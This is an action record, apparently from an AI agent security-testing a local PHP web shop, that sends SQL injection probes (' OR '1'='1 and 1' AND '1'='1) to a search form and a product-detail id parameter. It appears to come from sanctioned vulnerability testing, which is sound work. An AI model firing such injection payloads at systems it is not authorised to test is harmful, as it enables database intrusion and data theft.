# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_literal","params":{"form":{"search":"TEST123"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"有数据后搜索字面量基线","tool_name":"do_http_request"},{"identifier":"search_sqli_true","params":{"form":{"search":"' OR '1'='1"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"有数据后布尔真值注入对比","tool_name":"do_http_request"},{"identifier":"detail_id_1","params":{"timeout":15,"url":"http://127.0.0.1:8081/sku_product_detail.php?id=1"},"reason":"查看详情页及其参数处理","tool_name":"do_http_request"},{"identifier":"detail_id_sqli","params":{"query":{"id":"1' AND '1'='1"},"timeout":15,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"详情页 id 参数引号探测","tool_name":"do_http_request"}],"identifier":"search_with_data_and_detail"}
```

